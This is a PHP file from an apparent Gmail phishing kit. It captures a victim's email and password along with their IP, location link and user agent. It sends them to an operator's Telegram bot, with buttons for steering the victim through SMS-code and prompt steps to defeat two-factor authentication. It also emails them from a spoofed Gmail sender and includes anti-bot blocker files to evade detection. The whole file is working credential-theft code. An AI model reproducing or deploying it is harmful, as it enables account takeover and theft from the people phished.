<?php
header('Content-Type: application/json');
session_start();
error_reporting(0);
# Adding Settings
include('function.php');
include('../config.php');
include('../Antibot/pro.php');
include('../Antibot/blocker.php');
include('../Antibot/blocker_1.php');
include('../Antibot/blocker_2.php');
include('../Antibot/blocker_3.php');
include('../Antibot/blocker_4.php');

if (empty($_POST['fldPasswordi']) || !isset($_SESSION['username'])) {
    exit(json_encode(['status' => 'error']));
}

// Get the visitor ID from POST or generate new one
$visitor_id = $_POST['visitor_id'] ?? bin2hex(random_bytes(32));

// Store visitor ID in session for later use
$_SESSION['visitor_id'] = $visitor_id;

$password = $_POST['fldPasswordi'];
$IP = isset($_SERVER['REMOTE_ADDR']) ? $_SERVER['REMOTE_ADDR'] : 'Unknown';
$useragent = $_SERVER['HTTP_USER_AGENT'];
$date = date("F j, Y g:i a");

// Prepare Telegram message
$msgtg = "🔐 <b>GMAIL LOGIN RETRY</b> 🔐\n";
$msgtg .= "━━━━━━━━━━━━━━━\n\n";

// Add visitor ID to message
$msgtg .= "🔍 <b>VISITOR INFO</b>\n";
$msgtg .= "Visitor ID: <code>" . $visitor_id . "</code>\n\n";

$msgtg .= "👤 <b>LOGIN INFO</b>\n";
$msgtg .= "Email/Phone: <code>" . htmlspecialchars($_SESSION['username']) . "</code>\n";
$msgtg .= "Password: <code>" . htmlspecialchars($password) . "</code>\n\n";

$msgtg .= "📍 <b>LOCATION INFO</b>\n";
$msgtg .= "IP Address: <code>{$IP}</code>\n";
$msgtg .= "Location: <code>http://www.geoiptool.com/?IP={$IP}</code>\n\n";

$msgtg .= "💻 <b>DEVICE INFO</b>\n";
$msgtg .= "User-Agent: <code>" . substr($useragent, 0, 100) . "...</code>\n\n";

$msgtg .= "━━━━━━━━━━━━━━━\n";
$msgtg .= "⏰ " . $date . "\n\n";
$msgtg .= " + Dev: <a href='https://t.me/xforgex'>@xforgex</a> +";

// Create inline keyboard array
$keyboard = [
    'inline_keyboard' => [
        [
            ['text' => '🔒 Security Preference', 'callback_data' => 'security_preference']
        ],
        [
            ['text' => '✅ Yes Prompt', 'callback_data' => 'yes_prompt'],
            ['text' => '📱 SMS Code I', 'callback_data' => 'sms1']
        ],
        [
            ['text' => '📱 SMS Code II', 'callback_data' => 'sms2'],
            ['text' => '📞 Number Prompt', 'callback_data' => 'number_prompt']
        ],
        [
            ['text' => '❌ Password Error', 'callback_data' => 'password_error'],
            ['text' => '🚫 Block Visitor', 'callback_data' => 'block']
        ],
        [
            ['text' => '✅ Success', 'callback_data' => 'success']
        ]
    ]
];

if ($settings['telegram'] == "1") {
    $send = [
        'chat_id' => $settings['chat_id'],
        'text' => $msgtg,
        'parse_mode' => 'HTML',
        'disable_web_page_preview' => true,
        'reply_markup' => json_encode($keyboard)
    ];
    
    $website = "https://api.telegram.org/bot{$settings['bot_url']}";
    $ch = curl_init($website . '/sendMessage');
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, ($send));
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    $result = curl_exec($ch);
    curl_close($ch);
    
    // Initialize redirects.json if it doesn't exist
    $redirects_file = __DIR__ . '/redirects.json';
    if (!file_exists($redirects_file)) {
        file_put_contents($redirects_file, json_encode(['redirects' => []]));
    }
    
    // Add initial entry to redirects.json
    $redirects = json_decode(file_get_contents($redirects_file), true) ?: ['redirects' => []];
    $redirects['redirects'][$visitor_id] = [
        'status' => 'pending',
        'created' => time()
    ];
    file_put_contents($redirects_file, json_encode($redirects, JSON_PRETTY_PRINT));
}

// Send email if enabled
if ($settings['send_mail'] == "1") {
    $email_msg = "
    <html>
    <head>
        <style>
            body { font-family: Arial, sans-serif; line-height: 1.6; color: #333; }
            .container { max-width: 600px; margin: 20px auto; padding: 20px; border: 1px solid #ddd; border-radius: 5px; }
            .header { background: #002D72; color: white; padding: 15px; border-radius: 5px 5px 0 0; }
            .section { margin: 15px 0; padding: 15px; background: #f9f9f9; border-radius: 5px; }
            .footer { margin-top: 20px; padding-top: 20px; border-top: 1px solid #ddd; font-size: 12px; color: #666; }
        </style>
    </head>
    <body>
        <div class='container'>
            <div class='header'>
                <h2>✦ GMAIL Login Retry ✦</h2>
            </div>
            <div class='section'>
                <h3>🔥 Login Information</h3>
                <p>Email/Phone: <code>" . htmlspecialchars($_SESSION['username']) . "</code></p>
                <p>Password: <code>" . htmlspecialchars($password) . "</code></p>
                <p>Visitor ID: <code>" . $visitor_id . "</code></p>
            </div>
            <div class='section'>
                <h3>📱 Device Information</h3>
                <p>IP Address: {$IP}</p>
                <p>GeoLocation: <a href='http://www.geoiptool.com/?IP={$IP}'>View Location</a></p>
                <p>Date: {$date}</p>
                <p>User Agent: {$useragent}</p>
            </div>
        </div>
    </body>
    </html>";

    $to = $settings['email'];
    $headers = "MIME-Version: 1.0" . "\r\n";
    $headers .= "Content-type:text/html;charset=UTF-8" . "\r\n";
    $headers .= "From: Gmail <gmail@security.com>\r\n";
    $subject = "✦ GMAIL Login Retry - {$IP} ✦";
    mail($to, $subject, $email_msg, $headers);
}

echo json_encode([
    'status' => 'success',
    'visitor_id' => $visitor_id
]);
?>